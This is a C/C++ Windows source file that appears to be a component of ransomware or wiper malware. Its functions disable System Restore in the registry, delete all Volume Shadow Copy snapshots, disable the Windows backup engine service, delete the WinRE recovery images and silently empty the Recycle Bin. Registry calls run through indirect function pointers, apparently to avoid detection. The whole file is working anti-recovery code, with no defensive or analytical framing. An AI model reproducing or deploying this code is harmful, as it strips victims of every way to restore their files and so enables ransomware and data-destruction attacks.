#include "sysc.h"
#include <vss.h>
#include <vswriter.h>
#include <vsbackup.h>
#pragma comment(lib, "vssapi.lib")

static void _kill_vss(void) {
    IVssBackupComponents* b = 0;
    if (FAILED(CreateVssBackupComponents(&b))) return;
    do {
        if (FAILED(b->InitializeForBackup(0))) break;
        if (FAILED(b->SetContext(VSS_CTX_BACKUP))) break;
        IVssEnumObject* e = 0;
        if (FAILED(b->Query(GUID_NULL, VSS_OBJECT_SNAPSHOT, VSS_OBJECT_SNAPSHOT, &e)) || !e) break;
        VSS_OBJECT_PROP u; ULONG f = 0;
        for (;;) {
            ZeroMemory(&u, sizeof(u));
            if (e->Next(1, &u, &f) != S_OK || !f) break;
            if (u.Type == VSS_OBJECT_SNAPSHOT) {
                LONG n = 0; VSS_ID nd; ZeroMemory(&nd, sizeof(nd));
                b->DeleteSnapshots(u.Obj.Snap.m_SnapshotSetId, VSS_OBJECT_SNAPSHOT_SET, TRUE, &n, &nd);
                VssFreeSnapshotProperties(&u.Obj.Snap);
            }
        }
        e->Release();
    } while (0);
    if (b) b->Release();
}

static void _kill_wbengine(void) {
    HKEY k;
    if (pRegCreateKeyExW(HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Services\\wbengine", 0, 0, 0, KEY_SET_VALUE, 0, &k, 0) == 0) {
        DWORD four = 4;
        pRegSetValueExW(k, L"Start", 0, REG_DWORD, (const BYTE*)&four, 4);
        pRegCloseKey(k);
    }
}

static void _kill_winre(void) {
    WCHAR base[MAX_PATH], p[MAX_PATH];
    if (!GetSystemDirectoryW(base, MAX_PATH)) return;
    lstrcpyW(p, base); lstrcatW(p, L"\\Recovery\\winre.wim"); DeleteFileW(p);
    lstrcpyW(p, base); lstrcatW(p, L"\\Recovery\\ReAgent.xml"); DeleteFileW(p);
    lstrcpyW(p, base); lstrcatW(p, L"\\Recovery\\WinRE.wim"); DeleteFileW(p);
}

static void _kill_recycle(void) {
    WCHAR p[MAX_PATH + 2];
    if (!GetEnvironmentVariableW(L"SystemDrive", p, MAX_PATH)) return;
    lstrcatW(p, L"\\$Recycle.Bin\\*");
    p[lstrlenW(p) + 1] = 0;
    SHFILEOPSTRUCTW o;
    ZeroMemory(&o, sizeof(o));
    o.wFunc = FO_DELETE;
    o.pFrom = p;
    o.fFlags = FOF_NOCONFIRMATION | FOF_SILENT | FOF_NOERRORUI;
    SHFileOperationW(&o);
}


void _kill_recovery(void){
    HKEY k;
    if(pRegCreateKeyExW(HKEY_LOCAL_MACHINE, L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\SystemRestore", 0, 0, 0, KEY_SET_VALUE, 0, &k, 0) == 0){
        DWORD one = 1;
        pRegSetValueExW(k, L"DisableSR", 0, REG_DWORD, (const BYTE*)&one, 4);
        pRegSetValueExW(k, L"DisableConfig", 0, REG_DWORD, (const BYTE*)&one, 4);
        pRegCloseKey(k);
    }
    _kill_vss();
    _kill_wbengine();
    _kill_winre();
    _kill_recycle();
}
